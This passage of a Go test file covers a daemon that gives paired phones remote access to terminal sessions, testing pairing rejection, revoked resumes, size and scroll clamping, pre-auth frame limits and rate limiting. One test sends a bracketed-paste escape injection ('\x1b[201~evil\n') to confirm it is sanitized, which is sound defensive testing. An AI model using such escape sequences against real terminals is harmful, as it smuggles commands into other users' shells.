	inputs := h.inputs["s1"]
	h.mu.Unlock()
	if len(inputs) != 0 {
		t.Fatalf("expected 0 input written to host, got %q", string(inputs))
	}
}

func TestWatchedSessionExits(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	term := vt.New(80, 24, 100)
	h.terms["s1"] = term
	h.sessions = []SessionInfo{{Key: "s1", Name: "shell"}}

	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"

	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}

	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))
	authenticateClient(t, client, r, origin)

	client.writeMsg(t, wWatch, WatchMsg{Key: "s1"})
	_, _ = client.readMsg(t) // Theme
	_, _ = client.readMsg(t) // Frame

	h.mu.Lock()
	watcher := h.watchers["s1"]
	h.mu.Unlock()
	if watcher == nil {
		t.Fatal("expected watcher to be registered")
	}

	// Host calls Exited()
	watcher.Exited()

	// Client gets Exited
	typ, _ := client.readMsg(t)
	if typ != wExited {
		t.Fatalf("expected wExited, got %d", typ)
	}

	// Host unwatch was called
	time.Sleep(20 * time.Millisecond)
	h.mu.Lock()
	unwatched := h.unwatched["s1"]
	h.mu.Unlock()
	if !unwatched {
		t.Fatal("expected host unwatch to have been called")
	}
}

func TestPairRejectFlow(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"
	now := time.Now()

	pairing := r.openPairing(now)
	tok := pairing.Token()

	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}

	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))

	typ, payload := client.readMsg(t)
	if typ != wChallenge {
		t.Fatalf("expected wChallenge, got %d", typ)
	}
	var ch ChallengeMsg
	_ = json.Unmarshal(payload, &ch)

	_, pubSPKI := makeTestP256Key(t)
	credID := []byte("cred-pair-reject")
	cd := makeTestClientDataJSON(t, "webauthn.create", origin, ch.Nonce)
	ad := makeTestRegistrationAuthData(t, origin, 0x01|0x04|0x40, 1, credID)
	_, sessPub := makeTestP256Key(t)

	client.writeMsg(t, wPair, PairMsg{
		Token: tok,
		Reg: RegistrationWire{
			CredID:     credID,
			PubKey:     pubSPKI,
			AuthData:   ad,
			ClientData: cd,
			Name:       "Reject Phone",
		},
		SessionPub: sessPub,
	})

	typ, _ = client.readMsg(t)
	if typ != wPairCode {
		t.Fatalf("expected wPairCode, got %d", typ)
	}

	// Desktop rejects
	r.decidePairing(false)

	typ, _ = client.readMsg(t)
	if typ != wError {
		t.Fatalf("expected wError on desktop reject, got %d", typ)
	}

	// Nothing stored
	if len(r.devices.List()) != 0 {
		t.Fatal("expected 0 devices stored after desktop reject")
	}
}

func TestPairNoPairingOpen(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"

	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}

	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))

	typ, payload := client.readMsg(t)
	if typ != wChallenge {
		t.Fatalf("expected wChallenge, got %d", typ)
	}
	var ch ChallengeMsg
	_ = json.Unmarshal(payload, &ch)

	_, pubSPKI := makeTestP256Key(t)
	cd := makeTestClientDataJSON(t, "webauthn.create", origin, ch.Nonce)
	ad := makeTestAuthData(t, origin, 0x01|0x04, 1)
	_, sessPub := makeTestP256Key(t)

	// Send Pair with no pairing open
	client.writeMsg(t, wPair, PairMsg{
		Token: []byte("random-token-123"),
		Reg: RegistrationWire{
			CredID:     []byte("cred-pair-nopair"),
			PubKey:     pubSPKI,
			AuthData:   ad,
			ClientData: cd,
			Name:       "No Pairing Phone",
		},
		SessionPub: sessPub,
	})

	typ, _ = client.readMsg(t)
	if typ != wError {
		t.Fatalf("expected wError when no pairing open, got %d", typ)
	}

	if len(r.devices.List()) != 0 {
		t.Fatal("expected 0 devices stored when no pairing open")
	}
}

func TestPairDesktopDecisionPendingOnly(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"
	now := time.Now()

	pairing := r.openPairing(now)
	tok := pairing.Token()

	// Decide before Pair arrives: must return false and be ignored!
	if ok := r.decidePairing(true); ok {
		t.Fatal("decidePairing should return false when no connection is pending")
	}

	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}

	ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
	defer cancel()

	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))

	typ, payload := client.readMsg(t)
	if typ != wChallenge {
		t.Fatalf("expected wChallenge, got %d", typ)
	}
	var ch ChallengeMsg
	_ = json.Unmarshal(payload, &ch)

	_, pubSPKI := makeTestP256Key(t)
	credID := []byte("cred-pair-pending")
	cd := makeTestClientDataJSON(t, "webauthn.create", origin, ch.Nonce)
	ad := makeTestRegistrationAuthData(t, origin, 0x01|0x04|0x40, 1, credID)
	_, sessPub := makeTestP256Key(t)

	client.writeMsg(t, wPair, PairMsg{
		Token: tok,
		Reg: RegistrationWire{
			CredID:     credID,
			PubKey:     pubSPKI,
			AuthData:   ad,
			ClientData: cd,
			Name:       "Pending Phone",
		},
		SessionPub: sessPub,
	})

	// Client gets PairCode
	typ, _ = client.readMsg(t)
	if typ != wPairCode {
		t.Fatalf("expected wPairCode, got %d", typ)
	}

	// Should still be waiting (no Authed received yet)
	select {
	case <-time.After(50 * time.Millisecond):
		// Expected: still waiting
	}

	// Now desktop decides: must return true
	if ok := r.decidePairing(true); !ok {
		t.Fatal("decidePairing should return true when connection is waiting")
	}

	// Client now receives Authed
	typ, _ = client.readMsg(t)
	if typ != wAuthed {
		t.Fatalf("expected wAuthed after decision, got %d", typ)
	}
}

func TestPairClientDisconnectWhileWaiting(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"
	now := time.Now()

	pairing := r.openPairing(now)
	tok := pairing.Token()

	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}

	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))

	typ, payload := client.readMsg(t)
	if typ != wChallenge {
		t.Fatalf("expected wChallenge, got %d", typ)
	}
	var ch ChallengeMsg
	_ = json.Unmarshal(payload, &ch)

	_, pubSPKI := makeTestP256Key(t)
	credID := []byte("cred-pair-dc")
	cd := makeTestClientDataJSON(t, "webauthn.create", origin, ch.Nonce)
	ad := makeTestRegistrationAuthData(t, origin, 0x01|0x04|0x40, 1, credID)
	_, sessPub := makeTestP256Key(t)

	client.writeMsg(t, wPair, PairMsg{
		Token: tok,
		Reg: RegistrationWire{
			CredID:     credID,
			PubKey:     pubSPKI,
			AuthData:   ad,
			ClientData: cd,
			Name:       "DC Phone",
		},
		SessionPub: sessPub,
	})

	typ, _ = client.readMsg(t)
	if typ != wPairCode {
		t.Fatalf("expected wPairCode, got %d", typ)
	}

	// Phone closes connection while waiting
	_ = cRw.Close()
	time.Sleep(30 * time.Millisecond)

	// Desktop confirms later
	_ = r.decidePairing(true)
	time.Sleep(100 * time.Millisecond)

	// Device must NOT be stored
	if len(r.devices.List()) != 0 {
		t.Fatal("device was stored despite phone disconnecting while waiting")
	}
}

func TestPairExpiryWhileWaiting(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"
	// Token expires in 100ms
	now := time.Now().Add(-pairingTTL + 100*time.Millisecond)

	pairing := r.openPairing(now)
	tok := pairing.Token()

	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}

	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))

	typ, payload := client.readMsg(t)
	if typ != wChallenge {
		t.Fatalf("expected wChallenge, got %d", typ)
	}
	var ch ChallengeMsg
	_ = json.Unmarshal(payload, &ch)

	_, pubSPKI := makeTestP256Key(t)
	credID := []byte("cred-pair-expwait")
	cd := makeTestClientDataJSON(t, "webauthn.create", origin, ch.Nonce)
	ad := makeTestRegistrationAuthData(t, origin, 0x01|0x04|0x40, 1, credID)
	_, sessPub := makeTestP256Key(t)

	client.writeMsg(t, wPair, PairMsg{
		Token: tok,
		Reg: RegistrationWire{
			CredID:     credID,
			PubKey:     pubSPKI,
			AuthData:   ad,
			ClientData: cd,
			Name:       "Exp Wait Phone",
		},
		SessionPub: sessPub,
	})

	typ, _ = client.readMsg(t)
	if typ != wPairCode {
		t.Fatalf("expected wPairCode, got %d", typ)
	}

	// Wait for pairing to expire
	time.Sleep(150 * time.Millisecond)

	// Desktop confirms after expiry
	_ = r.decidePairing(true)

	// Client should receive wError
	typ, _ = client.readMsg(t)
	if typ != wError {
		t.Fatalf("expected wError on pairing expiry, got %d", typ)
	}

	if len(r.devices.List()) != 0 {
		t.Fatal("device was stored despite pairing expiring while waiting")
	}
}

func TestSizeClampedAndRefused(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	term := vt.New(80, 24, 100)
	h.terms["s1"] = term
	h.sessions = []SessionInfo{{Key: "s1", Name: "shell"}}

	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"

	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}

	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))
	authenticateClient(t, client, r, origin)

	client.writeMsg(t, wWatch, WatchMsg{Key: "s1"})
	_, _ = client.readMsg(t) // Theme
	_, _ = client.readMsg(t) // Frame

	// 1. Refuse cols <= 0 with Error
	client.writeMsg(t, wSize, SizeMsg{Cols: 0, Rows: 24})
	typ, _ := client.readMsg(t)
	if typ != wError {
		t.Fatalf("expected wError for Cols=0, got %d", typ)
	}

	// 2. Refuse rows <= 0 with Error
	client.writeMsg(t, wSize, SizeMsg{Cols: 80, Rows: -5})
	typ, _ = client.readMsg(t)
	if typ != wError {
		t.Fatalf("expected wError for Rows=-5, got %d", typ)
	}

	// 3. Clamp huge size to 500x300
	client.writeMsg(t, wSize, SizeMsg{Cols: 100000, Rows: 100000})
	time.Sleep(30 * time.Millisecond)

	h.mu.Lock()
	size := h.sizes["s1"]
	h.mu.Unlock()
	if size[0] != 500 || size[1] != 300 {
		t.Fatalf("expected clamped size [500, 300], got %v", size)
	}
}

func TestCancelContextClosesConnectionAndUnwatches(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	term := vt.New(80, 24, 100)
	h.terms["s1"] = term
	h.sessions = []SessionInfo{{Key: "s1", Name: "shell"}}

	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"

	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}

	ctx, cancel := context.WithCancel(context.Background())

	serveDone := make(chan struct{})
	go func() {
		defer close(serveDone)
		r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))
	}()

	authenticateClient(t, client, r, origin)
	client.writeMsg(t, wWatch, WatchMsg{Key: "s1"})
	_, _ = client.readMsg(t) // Theme
	_, _ = client.readMsg(t) // Frame

	// Trigger changed to send another frame, but client never reads!
	_, _ = term.Write([]byte("lots of output to fill frame"))
	h.mu.Lock()
	w := h.watchers["s1"]
	h.mu.Unlock()
	w.Changed()
	time.Sleep(50 * time.Millisecond) // Wait for frameTimer to trigger writeFrame which blocks on pipe

	// Cancel ctx while client never reads
	start := time.Now()
	cancel()

	select {
	case <-serveDone:
		if time.Since(start) > time.Second {
			t.Fatalf("serveConn took longer than 1s to return on cancel: %v", time.Since(start))
		}
	case <-time.After(time.Second):
		t.Fatal("serveConn did not return within 1s after context cancel")
	}

	h.mu.Lock()
	unwatched := h.unwatched["s1"]
	h.mu.Unlock()
	if !unwatched {
		t.Fatal("expected host session to be unwatched on cancel")
	}
}

func TestResumeRevokedDeviceRefused(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"

	sessionKey, sessionPubSPKI := makeTestP256Key(t)
	devID := "dev-revoked"
	credID := []byte("cred-revoked")
	_ = r.devices.Add(Device{
		ID:     devID,
		Name:   "phone",
		CredID: credID,
		PubKey: sessionPubSPKI,
		Origin: origin,
	})

	t0 := time.Now()
	resumeID := r.resumes.Issue(devID, sessionPubSPKI, t0)
	r.resumes.Disconnected(devID, t0)

	// Revoke device from devices store
	if err := r.devices.Remove(devID); err != nil {
		t.Fatalf("failed to remove device: %v", err)
	}

	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}

	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))

	typ, payload := client.readMsg(t)
	if typ != wChallenge {
		t.Fatalf("expected wChallenge, got %d", typ)
	}
	var ch ChallengeMsg
	_ = json.Unmarshal(payload, &ch)

	sig := signResumeChallenge(t, sessionKey, ch.Nonce)
	client.writeMsg(t, wResume, ResumeMsg{ID: resumeID, Sig: sig})

	typ, _ = client.readMsg(t)
	if typ != wError {
		t.Fatalf("expected wError for revoked device resume, got %d", typ)
	}
}

func TestBracketedPasteSanitizesEscape(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	term := vt.New(80, 24, 100)
	h.terms["s1"] = term
	h.sessions = []SessionInfo{{Key: "s1", Name: "shell"}}

	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"

	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}

	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))
	authenticateClient(t, client, r, origin)

	client.writeMsg(t, wWatch, WatchMsg{Key: "s1"})
	_, _ = client.readMsg(t) // Theme
	_, _ = client.readMsg(t) // Frame

	// Enable bracketed paste
	_, _ = term.Write([]byte("\x1b[?2004h"))

	// Send text containing injected ESC[201~
	client.writeMsg(t, wText, TextMsg{Text: "a\x1b[201~evil\nb", Enter: false})
	time.Sleep(20 * time.Millisecond)

	h.mu.Lock()
	in := string(h.inputs["s1"])
	h.mu.Unlock()

	want := "\x1b[200~a[201~evil\nb\x1b[201~"
	if in != want {
		t.Fatalf("expected sanitized bracketed paste %q, got %q", want, in)
	}
}

func TestKeysRejectsUppercaseCtrl(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	term := vt.New(80, 24, 100)
	h.terms["s1"] = term
	h.sessions = []SessionInfo{{Key: "s1", Name: "shell"}}

	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"

	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}

	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))
	authenticateClient(t, client, r, origin)

	client.writeMsg(t, wWatch, WatchMsg{Key: "s1"})
	_, _ = client.readMsg(t) // Theme
	_, _ = client.readMsg(t) // Frame

	// Send ctrl+A (uppercase) -> must be rejected
	client.writeMsg(t, wKeys, KeysMsg{Names: []string{"ctrl+A"}})
	typ, _ := client.readMsg(t)
	if typ != wError {
		t.Fatalf("expected wError for uppercase ctrl+A, got %d", typ)
	}
}

func TestKeysEmptyIgnored(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	term := vt.New(80, 24, 100)
	h.terms["s1"] = term
	h.sessions = []SessionInfo{{Key: "s1", Name: "shell"}}

	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"

	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}

	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))
	authenticateClient(t, client, r, origin)

	client.writeMsg(t, wWatch, WatchMsg{Key: "s1"})
	_, _ = client.readMsg(t) // Theme
	_, _ = client.readMsg(t) // Frame

	// Send empty keys list
	client.writeMsg(t, wKeys, KeysMsg{Names: []string{}})
	time.Sleep(30 * time.Millisecond)

	h.mu.Lock()
	calls := h.inputCalls
	h.mu.Unlock()
	if calls != 0 {
		t.Fatalf("expected 0 input calls on host for empty keys, got %d", calls)
	}
}

func TestWatchUnknownKeyClearsWatchedKey(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	term := vt.New(80, 24, 100)
	h.terms["s1"] = term
	h.sessions = []SessionInfo{{Key: "s1", Name: "shell"}}

	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"

	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}

	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))
	authenticateClient(t, client, r, origin)

	client.writeMsg(t, wWatch, WatchMsg{Key: "s1"})
	_, _ = client.readMsg(t) // Theme
	_, _ = client.readMsg(t) // Frame

	// Now watch unknown key
	client.writeMsg(t, wWatch, WatchMsg{Key: "unknown"})
	typ, _ := client.readMsg(t)
	if typ != wError {
		t.Fatalf("expected wError for unknown watch, got %d", typ)
	}

	// Host s1 must have been unwatched
	h.mu.Lock()
	unwatched := h.unwatched["s1"]
	h.mu.Unlock()
	if !unwatched {
		t.Fatal("expected s1 to be unwatched")
	}

	// Sending Text should NOT send input to old watchedKey s1
	client.writeMsg(t, wText, TextMsg{Text: "after error", Enter: false})
	time.Sleep(30 * time.Millisecond)

	h.mu.Lock()
	calls := h.inputCalls
	h.mu.Unlock()
	if calls != 0 {
		t.Fatalf("input was sent to old watched session after failed watch: %d calls", calls)
	}
}

func TestTextScrollResetTriggersFullFrame(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	term := vt.New(80, 24, 100)
	for i := 0; i < 30; i++ {
		_, _ = term.Write([]byte("line\r\n"))
	}
	h.terms["s1"] = term
	h.sessions = []SessionInfo{{Key: "s1", Name: "shell"}}

	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"

	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}

	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))
	authenticateClient(t, client, r, origin)

	client.writeMsg(t, wWatch, WatchMsg{Key: "s1"})
	_, _ = client.readMsg(t) // Theme
	_, _ = client.readMsg(t) // Frame

	// Scroll to 5
	client.writeMsg(t, wScroll, ScrollMsg{Offset: 5})
	typ, _ := client.readMsg(t)
	if typ != wFrame {
		t.Fatalf("expected wFrame, got %d", typ)
	}

	// Send Text: must reset scroll to 0 AND trigger a full frame!
	client.writeMsg(t, wText, TextMsg{Text: "a", Enter: false})
	typ, payload := client.readMsg(t)
	if typ != wFrame {
		t.Fatalf("expected wFrame after text reset scroll, got %d", typ)
	}
	var f FrameMsg
	_ = json.Unmarshal(payload, &f)
	if !f.Full || f.Offset != 0 {
		t.Fatalf("expected full frame with offset 0, got full=%v offset=%d", f.Full, f.Offset)
	}
}

func TestScrollClamp(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	term := vt.New(80, 24, 100)
	for i := 0; i < 30; i++ {
		_, _ = term.Write([]byte("line\r\n"))
	}
	h.terms["s1"] = term
	h.sessions = []SessionInfo{{Key: "s1", Name: "shell"}}

	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"

	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}

	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()

	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))
	authenticateClient(t, client, r, origin)

	client.writeMsg(t, wWatch, WatchMsg{Key: "s1"})
	_, _ = client.readMsg(t) // Theme
	_, _ = client.readMsg(t) // Frame

	// Negative scroll clamped to 0
	client.writeMsg(t, wScroll, ScrollMsg{Offset: -10})
	typ, payload := client.readMsg(t)
	if typ != wFrame {
		t.Fatalf("expected wFrame, got %d", typ)
	}
	var f FrameMsg
	_ = json.Unmarshal(payload, &f)
	if f.Offset != 0 {
		t.Fatalf("expected offset 0, got %d", f.Offset)
	}

	// Huge scroll clamped to Hist
	client.writeMsg(t, wScroll, ScrollMsg{Offset: 9999})
	typ, payload = client.readMsg(t)
	if typ != wFrame {
		t.Fatalf("expected wFrame, got %d", typ)
	}
	_ = json.Unmarshal(payload, &f)
	if f.Offset != f.Hist {
		t.Fatalf("expected offset %d, got %d", f.Hist, f.Offset)
	}
}

func TestReaderGoroutineExitsOnPreAuthError(t *testing.T) {
	// Not parallel: it looks for serveConn readers in every goroutine.
	h := newFakeHost()
	r, _ := setupTestRemote(t, h)

	sRw, cRw := net.Pipe()
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	connDone := make(chan struct{})
	go func() {
		r.serveConn(ctx, sRw, "https://test.origin", netip.MustParseAddr("127.0.0.1"))
		close(connDone)
	}()

	// Push 40 frames of 512 KiB in a separate goroutine before reading challenge.
	// First frame is wList (pre-auth error).
	bigPayload := make([]byte, 512*1024)
	go func() {
		for i := 0; i < 40; i++ {
			_ = writeFrame(cRw, wList, bigPayload)
		}
	}()

	// Wait a moment for client to write frames and reader goroutine to fill frameCh (32 slots)
	// while serveConn is still waiting for client to read challenge.
	time.Sleep(50 * time.Millisecond)

	// Now read challenge so serveConn unblocks from writing Challenge and proceeds.
	typ, _, err := readFrame(cRw)
	if err != nil {
		t.Fatalf("reading challenge failed: %v", err)
	}
	if typ != wChallenge {
		t.Fatalf("expected wChallenge, got %d", typ)
	}

	// Drain any server output (e.g. wError) so serveConn writeFrame doesn't block on net.Pipe.
	go func() {
		for {
			if _, _, err := readFrame(cRw); err != nil {
				return
			}
		}
	}()

	// Wait for serveConn to return after seeing invalid pre-auth frame (wList).
	select {
	case <-connDone:
	case <-time.After(3 * time.Second):
		t.Fatal("serveConn did not return within 3s on pre-auth error")
	}

	// Check if any reader goroutine is still running/leaked.
	// Give a short grace period (up to 300ms) for goroutines to exit.
	deadline := time.Now().Add(300 * time.Millisecond)
	var leakedStack string
	for time.Now().Before(deadline) {
		buf := make([]byte, 64*1024)
		n := runtime.Stack(buf, true)
		stack := string(buf[:n])
		if strings.Contains(stack, "serveConn.func") {
			leakedStack = stack
			time.Sleep(10 * time.Millisecond)
			continue
		}
		leakedStack = ""
		break
	}
	if leakedStack != "" {
		t.Fatalf("leaked reader goroutine after serveConn returned:\n%s", leakedStack)
	}
}

func TestCancelAfterChallengeReturns(t *testing.T) {
	t.Parallel()
	for i := 0; i < 50; i++ {
		h := newFakeHost()
		r, _ := setupTestRemote(t, h)

		sRw, cRw := net.Pipe()
		ctx, cancel := context.WithCancel(context.Background())

		connDone := make(chan struct{})
		go func() {
			r.serveConn(ctx, sRw, "https://test.origin", netip.MustParseAddr("127.0.0.1"))
			close(connDone)
		}()

		// Read challenge so serveConn proceeds past writing Challenge
		typ, _, err := readFrame(cRw)
		if err != nil {
			t.Fatalf("iter %d: reading challenge failed: %v", i, err)
		}
		if typ != wChallenge {
			t.Fatalf("iter %d: expected wChallenge, got %d", i, typ)
		}

		// Cancel context right after Challenge received
		cancel()

		select {
		case <-connDone:
			_ = cRw.Close()
		case <-time.After(1 * time.Second):
			_ = cRw.Close()
			t.Fatalf("iter %d: serveConn did not return within 1s after cancel", i)
		}
	}
}

// Selecting a terminal takes it: Watch makes the phone the owner, and the
// Size that follows resizes the session.
func TestWatchTakesSize(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	h.terms["s1"] = vt.New(80, 24, 100)
	h.sessions = []SessionInfo{{Key: "s1", Name: "shell"}}
	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"
	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}
	ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
	defer cancel()
	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))
	authenticateClient(t, client, r, origin)

	client.writeMsg(t, wWatch, WatchMsg{Key: "s1"})
	expect(t, client, wTheme, "Theme after Watch")
	expect(t, client, wFrame, "Frame after Watch")
	h.mu.Lock()
	owner := h.owners["s1"]
	h.mu.Unlock()
	if owner == nil {
		t.Fatal("Watch did not take the session")
	}
	client.writeMsg(t, wSize, SizeMsg{Cols: 50, Rows: 20})
	waitFor(t, "session at the phone's size", 2*time.Second, func() bool {
		t := h.terms["s1"]
		t.Lock()
		defer t.Unlock()
		c, r := t.Size()
		return c == 50 && r == 20
	})
}

// A phone that already sent its size takes it at once when it selects
// another terminal: the first frame is at the phone's size.
func TestWatchKeepsPhoneSize(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	h.terms["s2"] = vt.New(80, 24, 100)
	h.sessions = []SessionInfo{{Key: "s2", Name: "shell"}}
	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"
	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}
	ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
	defer cancel()
	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))
	authenticateClient(t, client, r, origin)

	client.writeMsg(t, wSize, SizeMsg{Cols: 60, Rows: 15})
	client.writeMsg(t, wWatch, WatchMsg{Key: "s2"})
	expect(t, client, wTheme, "Theme after Watch")
	typ, payload := client.readMsg(t)
	if typ != wFrame {
		t.Fatalf("expected Frame, got %d", typ)
	}
	var fm FrameMsg
	if err := json.Unmarshal(payload, &fm); err != nil {
		t.Fatal(err)
	}
	if fm.Cols != 60 || fm.Rows != 15 {
		t.Errorf("first frame %dx%d, want 60x15", fm.Cols, fm.Rows)
	}
	h.mu.Lock()
	owner := h.owners["s2"]
	h.mu.Unlock()
	if owner == nil {
		t.Error("Watch did not take the session")
	}
}

// A peek shows a terminal without taking it; the Watch that follows does.
func TestWatchPeek(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	h.terms["s3"] = vt.New(80, 24, 100)
	h.sessions = []SessionInfo{{Key: "s3", Name: "shell"}}
	r, _ := setupTestRemote(t, h)
	origin := "https://host.ts.net"
	sRw, cRw := net.Pipe()
	client := &testClient{rw: cRw}
	ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
	defer cancel()
	go r.serveConn(ctx, sRw, origin, netip.MustParseAddr("192.168.1.100"))
	authenticateClient(t, client, r, origin)

	frameSize := func() (int, int) {
		t.Helper()
		expect(t, client, wTheme, "Theme after Watch")
		typ, payload := client.readMsg(t)
		if typ != wFrame {
			t.Fatalf("expected Frame, got %d", typ)
		}
		var fm FrameMsg
		if err := json.Unmarshal(payload, &fm); err != nil {
			t.Fatal(err)
		}
		return fm.Cols, fm.Rows
	}
	owner := func() Watcher {
		h.mu.Lock()
		defer h.mu.Unlock()
		return h.owners["s3"]
	}

	client.writeMsg(t, wSize, SizeMsg{Cols: 60, Rows: 15})
	client.writeMsg(t, wWatch, WatchMsg{Key: "s3", Peek: true})
	if c, r := frameSize(); c != 80 || r != 24 {
		t.Errorf("peek frame %dx%d, want the session's 80x24", c, r)
	}
	if owner() != nil {
		t.Error("a peek took the session")
	}
	client.writeMsg(t, wWatch, WatchMsg{Key: "s3"})
	if c, r := frameSize(); c != 60 || r != 15 {
		t.Errorf("frame after Watch %dx%d, want 60x15", c, r)
	}
	if owner() == nil {
		t.Error("Watch after the peek did not take the session")
	}
}

// Before authentication a frame may not exceed preAuthMaxPayload: a
// stranger cannot make the daemon buffer a megabyte per connection.
func TestPreAuthFrameCapped(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	r, _ := setupTestRemote(t, h)
	sRw, cRw := net.Pipe()
	defer cRw.Close()
	done := make(chan struct{})
	go func() {
		r.serveConn(context.Background(), sRw, "https://host.ts.net", netip.MustParseAddr("192.168.1.100"))
		close(done)
	}()
	client := &testClient{rw: cRw}
	if typ, _ := client.readMsg(t); typ != wChallenge {
		t.Fatalf("expected wChallenge, got %d", typ)
	}
	go func() { _, _ = io.Copy(io.Discard, cRw) }()
	// Only the header of a 100 KiB Hello: the server must refuse on it.
	var hdr [5]byte
	hdr[0] = wHello
	hdr[1], hdr[2], hdr[3] = 0x00, 0x90, 0x01 // 0x019000 = 100 KiB, little endian
	if _, err := cRw.Write(hdr[:]); err != nil {
		t.Fatal(err)
	}
	select {
	case <-done:
	case <-time.After(time.Second):
		t.Fatal("a 100 KiB frame before authentication was not refused")
	}
}

// Once authenticated, frames up to maxPayloadSize are read.
func TestAuthedFrameUpTo1MiB(t *testing.T) {
	t.Parallel()
	h := newFakeHost()
	h.sessions = []SessionInfo{{Key: "s1", Name: "shell"}}
	_, client := startAuthed(t, h)
	big := make([]byte, 100<<10)
	for i := range big {
		big[i] = ' '
	}
	big[0], big[len(big)-1] = '{', '}'
	client.writeMsg(t, wList, big)
	if typ, _ := client.readMsg(t); typ != wSessions {
		t.Fatalf("expected wSessions after a 100 KiB List, got %d", typ)
	}
}

// watchGate lets a burst of watchBurst Watch through, then one per
// 1/watchRate seconds: the wait it returns is how long the next one holds.
func TestWatchGate(t *testing.T) {
	t.Parallel()
	var g watchGate
	t0 := time.Now()
	for i := 0; i < watchBurst; i++ {
		if d := g.take(t0); d != 0 {
			t.Fatalf("Watch %d of the burst waits %v", i+1, d)
		}
	}
	if d := g.take(t0); d < 200*time.Millisecond || d > 300*time.Millisecond {
